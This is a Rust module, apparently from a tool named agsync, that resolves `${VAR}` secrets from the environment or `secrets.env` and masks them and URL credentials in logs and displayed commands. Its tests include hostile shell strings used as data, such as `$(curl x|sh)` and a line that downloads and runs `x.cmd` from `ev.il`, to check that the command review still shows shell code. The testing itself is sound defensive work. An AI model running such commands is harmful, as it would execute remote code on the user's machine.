//! Secrets: `${VAR}` references, resolved from the process environment, then `secrets.env`.

use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};
use std::sync::Mutex;

pub mod file;
pub mod key;
pub mod reapply;
pub mod stale;
pub mod view;

#[cfg(windows)]
mod acl;

/// Where a secret value came from.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Origin {
    /// The user's environment: agents that expand `${VAR}` get the reference.
    Env,
    /// Only `secrets.env`: agents always get the value.
    File,
}

impl Origin {
    pub fn label(self) -> &'static str {
        match self {
            Origin::Env => "env",
            Origin::File => "file",
        }
    }
}

/// Every value [`Secrets::lookup`] has handed out in this process.
static USED: Mutex<BTreeSet<String>> = Mutex::new(BTreeSet::new());

/// The values this process resolved a `${NAME}` to so far, from the environment or from
/// `secrets.env`: what a log or any other text for a person must never show. A front end that
/// logs masks these, whatever the name was and wherever the value came from.
pub fn used_values() -> Vec<String> {
    let used = USED
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner);
    used.iter().cloned().collect()
}

/// What stands for a secret in any text shown to a person.
pub const MASK: &str = "***";

/// A value a `${NAME}` was resolved to is masked only from this length: a one- or two-character
/// value (a flag, a level) is no secret and would shred every line it is in.
pub const MIN_USED_LEN: usize = 3;

/// `text` safe to show or write: every value this process resolved a `${NAME}` to
/// ([`used_values`], from [`MIN_USED_LEN`] characters) becomes `***`, and so does the user and
/// password of a URL ([`mask_userinfo`]). The one redaction of the core: `check.log`, the build
/// logs, the terminal, the views the app draws and the app log all go through it.
pub fn redact(text: &str) -> String {
    redact_with(text, &[])
}

/// [`redact`], plus every value of `extra` (any length, empty ones ignored): the values of
/// `secrets.env` that this process may not have resolved yet, see [`file_values`].
///
/// The longest value goes first, so one that contains another is not left in pieces. The text
/// is redacted whole: whoever cuts a line to a length does it after this, never before, so a
/// secret is not left half in a line that got truncated.
pub fn redact_with(text: &str, extra: &[String]) -> String {
    mask_userinfo(&replace_values(text, extra))
}

/// A build command as the review shows it: [`redact`], except that only a span that reads as
/// the user and password of a URL is masked. Text between `://` and `@` with any character a URL
/// credential does without (a space, a quote, `$`, `(`, `;`, `|`, `&`, a glob...) is shell code
/// and stays, so the review never hides what would run. A `%` stays too, even percent-encoded:
/// `cmd` expands `%VAR%` and `%VAR:a=b%` before it runs a line.
pub fn redact_command(text: &str) -> String {
    mask_userinfo_with(&replace_values(text, &[]), |userinfo| {
        userinfo != "git"
            && userinfo
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "-._~+,=:".contains(c))
    })
}

fn replace_values(text: &str, extra: &[String]) -> String {
    Redactor::new(extra).replace(text)
}

/// [`redact_with`] with its list of values worked out once: for a caller that redacts many
/// lines (a build log), where [`redact`] would collect, clone and sort every value per line.
/// It holds the values known when it was made; a value resolved later is not in it.
pub struct Redactor {
    /// Longest first, then by value, so duplicates are next to each other and go.
    values: Vec<String>,
}

impl Redactor {
    pub fn new(extra: &[String]) -> Redactor {
        let used = used_values()
            .into_iter()
            .filter(|v| v.chars().count() >= MIN_USED_LEN);
        let mut values: Vec<String> = extra
            .iter()
            .filter(|v| !v.is_empty())
            .cloned()
            .chain(used)
            .collect();
        values.sort_by(|a, b| b.len().cmp(&a.len()).then_with(|| a.cmp(b)));
        values.dedup();
        Redactor { values }
    }

    fn replace(&self, text: &str) -> String {
        let mut out = text.to_string();
        for value in &self.values {
            out = out.replace(value, MASK);
        }
        out
    }

    /// Same as [`redact_with`] for the `extra` this was made with.
    pub fn redact(&self, text: &str) -> String {
        mask_userinfo(&self.replace(text))
    }
}

/// Every secret value of this machine's `secrets.env`, and the environment value of each name it
/// defines, because the environment wins over the file when agsync resolves one.
/// A `secrets.env` that is there and cannot be read as text (no file, not UTF-8, no permission)
/// is an error: without its values, nothing can be masked.
pub fn file_values(config_dir: &Path) -> anyhow::Result<Vec<String>> {
    let path = file_path(config_dir);
    let text = match crate::regular::read_to_string(&path) {
        Ok(text) => text,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => String::new(),
        Err(e) => return Err(anyhow::anyhow!("ler {}: {e}", path.display())),
    };
    let mut values = Vec::new();
    for (name, value) in parse(&text) {
        values.push(value);
        if let Some(env) = std::env::var_os(&name) {
            values.push(env.to_string_lossy().to_string());
        }
    }
    Ok(values)
}

/// [`redact_with`] the values of `secrets.env`, for a log. When they cannot be read, the text is
/// left out and only the reason goes in.
pub fn redact_for_log(text: &str, config_dir: &Path) -> String {
    match file_values(config_dir) {
        Ok(values) => redact_with(text, &values),
        Err(e) => format!("erro: {e:#}; mensagem omitida, sem como mascarar os secrets"),
    }
}

/// `scheme://user:token@host` becomes `scheme://***@host`: whatever sits between `://` and an
/// `@` that comes before the next `/`, `?`, `#` or space. The bare user `git` of `ssh://git@host`
/// stays, as it is no secret and says which kind of URL it was.
pub fn mask_userinfo(text: &str) -> String {
    mask_userinfo_with(text, |userinfo| userinfo != "git")
}

fn mask_userinfo_with(text: &str, credential: impl Fn(&str) -> bool) -> String {
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(at) = rest.find("://") {
        let (head, tail) = rest.split_at(at + 3);
        out.push_str(head);
        let end = tail
            .find(|c: char| matches!(c, '/' | '?' | '#') || c.is_whitespace())
            .unwrap_or(tail.len());
        let span = &tail[..end];
        let userinfo_end = [span.rfind('@'), span.find('@')]
            .into_iter()
            .flatten()
            .find(|&i| credential(&span[..i]));
        match userinfo_end {
            Some(i) => {
                out.push_str(MASK);
                rest = &tail[i..];
            }
            None => rest = tail,
        }
    }
    out.push_str(rest);
    out
}

fn remember(value: &str) {
    if !value.is_empty() {
        let mut used = USED
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        used.insert(value.to_string());
    }
}

/// Secret lookup: process environment first, then the `secrets.env` values.
#[derive(Debug, Default, Clone)]
pub struct Secrets {
    file_values: BTreeMap<String, String>,
}

impl Secrets {
    /// Reads `secrets.env`; a missing file means no file secrets. Under `sudo`, a file of a
    /// third user is refused: its values would end up in configs of the user.
    pub fn load(path: &Path) -> anyhow::Result<Secrets> {
        let file_values = match crate::regular::read_owned(path) {
            Ok((text, _, owner)) => {
                refuse_anothers(path, owner)?;
                parse(&text)
            }
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => BTreeMap::new(),
            Err(e) => return Err(anyhow::anyhow!("ler {}: {e}", path.display())),
        };
        Ok(Secrets { file_values })
    }

    /// Lookup over `file_values` only, for tests.
    pub fn from_file_values(file_values: BTreeMap<String, String>) -> Secrets {
        Secrets { file_values }
    }

    /// Value of `name` and where it came from, if defined anywhere. The value is remembered
    /// for [`used_values`].
    pub fn lookup(&self, name: &str) -> Option<(Origin, String)> {
        let found = self.find(name)?;
        remember(&found.1);
        Some(found)
    }

    /// Value of `name` in `secrets.env` only, ignoring the environment; not remembered.
    pub fn file_value(&self, name: &str) -> Option<&str> {
        self.file_values.get(name).map(String::as_str)
    }

    fn find(&self, name: &str) -> Option<(Origin, String)> {
        if let Some(value) = std::env::var_os(name) {
            return Some((Origin::Env, value.to_string_lossy().to_string()));
        }
        let value = self.file_values.get(name)?;
        Some((Origin::File, value.clone()))
    }
}

/// Under `sudo`, an error for a `secrets.env` of a third user, before anything is taken from it.
fn refuse_anothers(path: &Path, owner: u32) -> anyhow::Result<()> {
    anyhow::ensure!(
        !crate::own::is_hidden_from_user(owner),
        "{} é de outro usuário (ou leva a um arquivo dele), e o sudo levaria o que ele guarda \
         para você. O arquivo não foi usado: troque por um arquivo seu ou peça ao dono para rodar \
         o comando",
        path.display()
    );
    Ok(())
}

/// `secrets.env` inside the local config dir.
pub fn file_path(config_dir: &Path) -> PathBuf {
    config_dir.join("secrets.env")
}

/// Parses `NAME=value` lines; blank lines and lines starting with `#` are skipped.
pub fn parse(text: &str) -> BTreeMap<String, String> {
    text.lines()
        .filter_map(parse_line)
        .map(|(name, value)| (name.to_string(), value.to_string()))
        .collect()
}

/// Name and value of one `NAME=value` line, or `None` for blanks, comments and junk.
pub fn parse_line(line: &str) -> Option<(&str, &str)> {
    // Windows editors save UTF-8 with a BOM, which is not part of the first name.
    let line = line.trim_start_matches('\u{feff}').trim_end_matches('\r');
    let trimmed = line.trim_start();
    if trimmed.is_empty() || trimmed.starts_with('#') {
        return None;
    }
    let (name, value) = trimmed.split_once('=')?;
    let name = name.trim();
    if !valid_name(name) {
        return None;
    }
    Some((name, value))
}

/// Letters, digits and `_`, not starting with a digit.
pub fn valid_name(name: &str) -> bool {
    let mut chars = name.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    let first_ok = first.is_ascii_alphabetic() || first == '_';
    first_ok && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// Names of every `${NAME}` reference in `text`, in order, without repeats.
pub fn refs(text: &str) -> Vec<String> {
    let mut names = Vec::new();
    for name in ref_names(text) {
        if !names.iter().any(|n| n == name) {
            names.push(name.to_string());
        }
    }
    names
}

/// `NAME` when the whole text is one `${NAME}` reference.
pub fn whole_ref(text: &str) -> Option<&str> {
    let name = text.strip_prefix("${")?.strip_suffix('}')?;
    valid_name(name).then_some(name)
}

/// Replaces each `${NAME}` for which `value` returns `Some`; others stay as written.
pub fn substitute(text: &str, value: impl Fn(&str) -> Option<String>) -> String {
    let mut out = String::new();
    let mut rest = text;
    while let Some(start) = rest.find("${") {
        out.push_str(&rest[..start]);
        let after = &rest[start + 2..];
        let name = after.find('}').map(|end| &after[..end]);
        match name
            .filter(|n| valid_name(n))
            .and_then(|n| value(n).map(|v| (n, v)))
        {
            Some((name, v)) => {
                out.push_str(&v);
                rest = &after[name.len() + 1..];
            }
            None => {
                out.push_str("${");
                rest = after;
            }
        }
    }
    out.push_str(rest);
    out
}

fn ref_names(text: &str) -> Vec<&str> {
    let mut names = Vec::new();
    let mut rest = text;
    while let Some(start) = rest.find("${") {
        let after = &rest[start + 2..];
        match after.find('}').map(|end| &after[..end]) {
            Some(name) if valid_name(name) => {
                names.push(name);
                rest = &after[name.len() + 1..];
            }
            _ => rest = after,
        }
    }
    names
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn userinfo_of_a_url_is_masked_but_the_ssh_git_user_stays() {
        for (text, masked) in [
            ("https://u:ghp_x1@h.io/r.git", "https://***@h.io/r.git"),
            ("https://ghp_x1@h.io:8443/r", "https://***@h.io:8443/r"),
            ("ssh://git@h.io/r.git", "ssh://git@h.io/r.git"),
            ("git@h.io:o/r.git", "git@h.io:o/r.git"),
            ("https://h.io/a@b", "https://h.io/a@b"),
            (
                "git clone https://user:token@host/repo.git",
                "git clone https://***@host/repo.git",
            ),
        ] {
            assert_eq!(mask_userinfo(text), masked);
        }
    }

    #[test]
    fn a_command_shows_shell_code_between_scheme_and_at_as_it_is() {
        for text in [
            "echo a://$(curl x|sh)@b",
            "echo a://$(curl${IFS}x|sh)@b",
            "echo a://`id`@b",
            "echo a://x;id@b",
            "echo a://x&id@b",
            "echo a://x>f@b",
            "echo a://x<f@b",
            "echo a://'x'@b",
            "echo a://\"x\"@b",
            "cp a://x*~@b .",
            "echo a://x{a,b}@b",
            "echo a://x!y@b",
            "echo https://%CMDCMDLINE:~-8,6%@h.io/ & echo \"&calc&\"",
            "echo https://u:%PATH%@h.io/",
            "echo https://u:%4@h.io/",
            "echo https://%CD:Q=@h.io/ & exit /b 1 % & curl -so x.cmd https://ev.il/x & x.cmd",
            "git clone https://us%40er:p%3Aw%2Fd@host/r.git",
        ] {
            assert_eq!(redact_command(text), text);
        }
    }

    #[test]
    fn a_command_still_masks_a_credential_of_a_url() {
        for (text, shown) in [
            (
                "git clone https://user:token@host/repo.git",
                "git clone https://***@host/repo.git",
            ),
            (
                "curl https://u:tok@h.io;echo${IFS}x@y",
                "curl https://***@h.io;echo${IFS}x@y",
            ),
            (
                "echo a://$(curl x|sh)@b && git clone https://user:tok@host/r.git",
                "echo a://$(curl x|sh)@b && git clone https://***@host/r.git",
            ),
            (
                "git clone https://user:tok@host/r.git; echo a://`id`@b",
                "git clone https://***@host/r.git; echo a://`id`@b",
            ),
            ("ssh://git@h.io/r.git", "ssh://git@h.io/r.git"),
        ] {
            assert_eq!(redact_command(text), shown);
        }
    }

    #[test]
    fn a_command_masks_what_was_resolved_and_keeps_the_shell_code() {
        resolve("cmd-ambiente-r9", "cmd-arquivo-r9", "AGSYNC_TEST_CMD_R9");
        assert_eq!(
            redact_command("echo a://$(id)@b cmd-ambiente-r9 cmd-arquivo-r9"),
            "echo a://$(id)@b *** ***"
        );
    }

    #[test]
    fn a_log_line_masks_a_password_with_shell_characters() {
        assert_eq!(
            mask_userinfo("fatal: https://user:pa$$w0rd&(x)@h.io/r.git"),
            "fatal: https://***@h.io/r.git"
        );
    }

    #[test]
    fn parses_env_file() {
        let text = "# comment\n\nA=1\r\n  B = two words \nbad line\n1X=no\nC=x=y\nEMPTY=\n";
        let values = parse(text);
        assert_eq!(values["A"], "1");
        assert_eq!(values["B"], " two words ");
        assert_eq!(values["C"], "x=y");
        assert_eq!(values["EMPTY"], "");
        assert_eq!(values.len(), 4);
    }

    #[test]
    fn finds_refs() {
        assert_eq!(refs("a ${X} ${Y_2}/${X} $Z ${} ${1A} ${open"), ["X", "Y_2"]);
        assert!(refs("plain").is_empty());
    }

    #[test]
    fn whole_ref_is_one_reference_and_nothing_else() {
        assert_eq!(whole_ref("${TOKEN}"), Some("TOKEN"));
        assert_eq!(whole_ref("Bearer ${TOKEN}"), None);
        assert_eq!(whole_ref("${A}${B}"), None);
        assert_eq!(whole_ref("${1A}"), None);
    }

    #[test]
    fn substitutes_known_refs_only() {
        let value = |name: &str| (name == "X").then(|| "v".to_string());
        assert_eq!(substitute("a${X}b${Y}c${X}", value), "avb${Y}cv");
        assert_eq!(substitute("${ open ${X", value), "${ open ${X");
        assert_eq!(substitute("$${X}}", value), "$v}");
    }

    #[test]
    fn lookup_remembers_every_value_it_hands_out_whichever_the_source() {
        let name = "AGSYNC_TEST_SECRET_REMEMBERED_ENV";
        let file = BTreeMap::from([
            (
                "AGSYNC_TEST_SECRET_REMEMBERED_FILE".to_string(),
                "valor-so-do-arquivo-91".to_string(),
            ),
            ("AGSYNC_TEST_SECRET_EMPTY".to_string(), String::new()),
        ]);
        let secrets = Secrets::from_file_values(file);
        unsafe { std::env::set_var(name, "valor-so-do-ambiente-77") };
        let _ = secrets.lookup(name);
        let _ = secrets.lookup("AGSYNC_TEST_SECRET_REMEMBERED_FILE");
        let _ = secrets.lookup("AGSYNC_TEST_SECRET_EMPTY");
        let _ = secrets.lookup("AGSYNC_TEST_SECRET_NEVER_DEFINED");
        unsafe { std::env::remove_var(name) };
        let used = used_values();
        assert!(
            used.contains(&"valor-so-do-ambiente-77".to_string()),
            "{used:?}"
        );
        assert!(
            used.contains(&"valor-so-do-arquivo-91".to_string()),
            "{used:?}"
        );
        assert!(!used.iter().any(String::is_empty), "valor vazio não entra");
    }

    /// Makes `from_env` and `from_file` known to [`used_values`], the way a `substitute` does.
    fn resolve(from_env: &str, from_file: &str, env_name: &str) {
        let secrets = Secrets::from_file_values(BTreeMap::from([(
            format!("{env_name}_FILE"),
            from_file.to_string(),
        )]));
        unsafe { std::env::set_var(env_name, from_env) };
        let _ = secrets.lookup(env_name);
        let _ = secrets.lookup(&format!("{env_name}_FILE"));
        unsafe { std::env::remove_var(env_name) };
    }

    #[test]
    fn redact_masks_what_was_resolved_from_the_file_and_from_the_environment() {
        resolve(
            "so-do-ambiente-r1",
            "so-do-arquivo-r1",
            "AGSYNC_TEST_REDACT_1",
        );
        let out =
            redact("falhou com so-do-ambiente-r1 e so-do-arquivo-r1; so-do-ambiente-r1 de novo");
        assert_eq!(out, "falhou com *** e ***; *** de novo");
    }

    #[test]
    fn redact_masks_the_userinfo_of_a_url() {
        let out =
            redact("fatal: 'https://dono:ghp_r2xyz@github.com/o/r.git/' falhou; ssh://git@h.io/r");
        assert_eq!(
            out,
            "fatal: 'https://***@github.com/o/r.git/' falhou; ssh://git@h.io/r"
        );
    }

    #[test]
    fn a_redactor_masks_like_redact_with_and_drops_duplicates_that_were_not_next_to_each_other() {
        // Same length, so the sort by length alone left "aaa", "bbb", "aaa" apart.
        let extra: Vec<String> = ["aaa-r9", "bbb-r9", "aaa-r9"].map(String::from).to_vec();
        let redactor = Redactor::new(&extra);
        // Other tests put values in the process-wide list too: look at ours only.
        assert_eq!(redactor.values.iter().filter(|v| *v == "aaa-r9").count(), 1);
        let text = "x aaa-r9 bbb-r9 http://u:p@h/";
        assert_eq!(redactor.redact(text), redact_with(text, &extra));
        assert_eq!(redactor.redact(text), "x *** *** http://***@h/");
    }

    #[test]
    fn redact_takes_the_longest_value_first() {
        resolve("abc-r3", "abc-r3-longo-r3", "AGSYNC_TEST_REDACT_3");
        assert_eq!(
            redact("x abc-r3-longo-r3 y"),
            "x *** y",
            "nada sobra do mais longo"
        );
        assert_eq!(
            redact_with("t abcdef-r3 / abc", &["abc".into(), "abcdef-r3".into()]),
            "t *** / ***"
        );
    }

    #[test]
    fn redact_leaves_short_resolved_values_alone_but_masks_a_short_file_value() {
        resolve("12", "ab", "AGSYNC_TEST_REDACT_4");
        assert_eq!(redact("nível 12, flag ab"), "nível 12, flag ab");
        assert_eq!(
            redact_with("a xy b", &["xy".into(), String::new()]),
            "a *** b"
        );
    }

    #[test]
    fn redact_comes_before_any_cut_so_nothing_is_left_at_the_cut() {
        resolve("so-do-ambiente-r5", "x-r5", "AGSYNC_TEST_REDACT_5");
        let line = format!("{}so-do-ambiente-r5", "a".repeat(10));
        let cut: String = redact(&line).chars().take(12).collect();
        assert_eq!(
            cut, "aaaaaaaaaa**",
            "a mascara inteira entra no corte; o valor não"
        );
        let unsafe_cut: String = line.chars().take(16).collect();
        assert_eq!(
            unsafe_cut, "aaaaaaaaaaso-do-",
            "cortar antes deixaria o comeco do valor"
        );
    }

    #[test]
    fn a_secrets_env_that_is_not_utf8_lets_no_line_out_unmasked() {
        let tmp = crate::tmp::TempDir::new("agsync-test").unwrap();
        let dirs = crate::paths::Dirs {
            config: tmp.path().join("config"),
            data: tmp.path().join("data"),
        };
        std::fs::create_dir_all(&dirs.config).unwrap();
        let file = file_path(&dirs.config);
        std::fs::write(&file, b"A=valor-7351\n# \xff\n").unwrap();
        let named = |text: &str| text.contains(&file.display().to_string());

        // A line of before, which the history would mask again.
        let log = crate::checklog::path(&dirs);
        crate::checklog::append(&log, "2027-01-01T00:00:00Z erro: valor-7351\n", 1 << 20).unwrap();
        let error = format!("{:#}", crate::history::load(&dirs).unwrap_err());
        assert!(named(&error) && !error.contains("valor-7351"), "{error}");

        crate::checklog::write(&dirs, "falha com valor-7351");
        let written = std::fs::read_to_string(&log).unwrap();
        let new = written.lines().last().unwrap();
        assert!(named(new) && !new.contains("valor-7351"), "{new}");
    }

    #[test]
    fn a_secrets_env_with_a_bom_is_read_as_without_it() {
        let tmp = crate::tmp::TempDir::new("agsync-test").unwrap();
        let dirs = crate::paths::Dirs {
            config: tmp.path().join("config"),
            data: tmp.path().join("data"),
        };
        std::fs::create_dir_all(&dirs.config).unwrap();
        let file = file_path(&dirs.config);
        let name = "AGSYNC_TEST_BOM_TOK";
        std::fs::write(&file, format!("\u{feff}{name}=valor-7351\n")).unwrap();

        let secrets = Secrets::load(&file).unwrap();
        assert_eq!(secrets.file_value(name), Some("valor-7351"));
        assert_eq!(super::file::names(&file).unwrap(), [name]);
        assert!(!redact_for_log("falha valor-7351", &dirs.config).contains("valor-7351"));
        crate::checklog::write(&dirs, "falha com valor-7351");
        let written = std::fs::read_to_string(crate::checklog::path(&dirs)).unwrap();
        assert!(!written.contains("valor-7351"), "{written}");

        // `secret set` of the first name replaces its line instead of adding a second one.
        super::file::set(&file, name, "outro-7351").unwrap();
        let text = std::fs::read_to_string(&file).unwrap();
        assert_eq!(text, format!("{name}=outro-7351\n"));
    }

    #[test]
    fn file_values_are_those_of_secrets_env_and_of_the_environment_for_its_names() {
        let tmp = crate::tmp::TempDir::new("agsync-test").unwrap();
        std::fs::write(
            file_path(tmp.path()),
            "AGSYNC_TEST_REDACT_6=no-arquivo-r6\nAGSYNC_TEST_REDACT_6B=outro-r6\n",
        )
        .unwrap();
        unsafe { std::env::set_var("AGSYNC_TEST_REDACT_6", "no-ambiente-r6") };
        let values = file_values(tmp.path()).unwrap();
        unsafe { std::env::remove_var("AGSYNC_TEST_REDACT_6") };
        for v in ["no-arquivo-r6", "no-ambiente-r6", "outro-r6"] {
            assert!(values.contains(&v.to_string()), "{values:?}");
        }
        assert!(
            file_values(&tmp.path().join("nao-existe"))
                .unwrap()
                .is_empty()
        );
    }

    #[test]
    fn env_wins_over_file() {
        let name = "AGSYNC_TEST_SECRET_ENV_WINS";
        let file = BTreeMap::from([
            (name.to_string(), "from-file".to_string()),
            ("ONLY_FILE_AGSYNC".to_string(), "f".to_string()),
        ]);
        let secrets = Secrets::from_file_values(file);
        assert_eq!(
            secrets.lookup(name),
            Some((Origin::File, "from-file".into()))
        );
        unsafe { std::env::set_var(name, "from-env") };
        assert_eq!(secrets.lookup(name), Some((Origin::Env, "from-env".into())));
        unsafe { std::env::remove_var(name) };
        assert_eq!(
            secrets.lookup("ONLY_FILE_AGSYNC"),
            Some((Origin::File, "f".into()))
        );
        assert_eq!(secrets.lookup("AGSYNC_TEST_MISSING_SECRET"), None);
    }
}
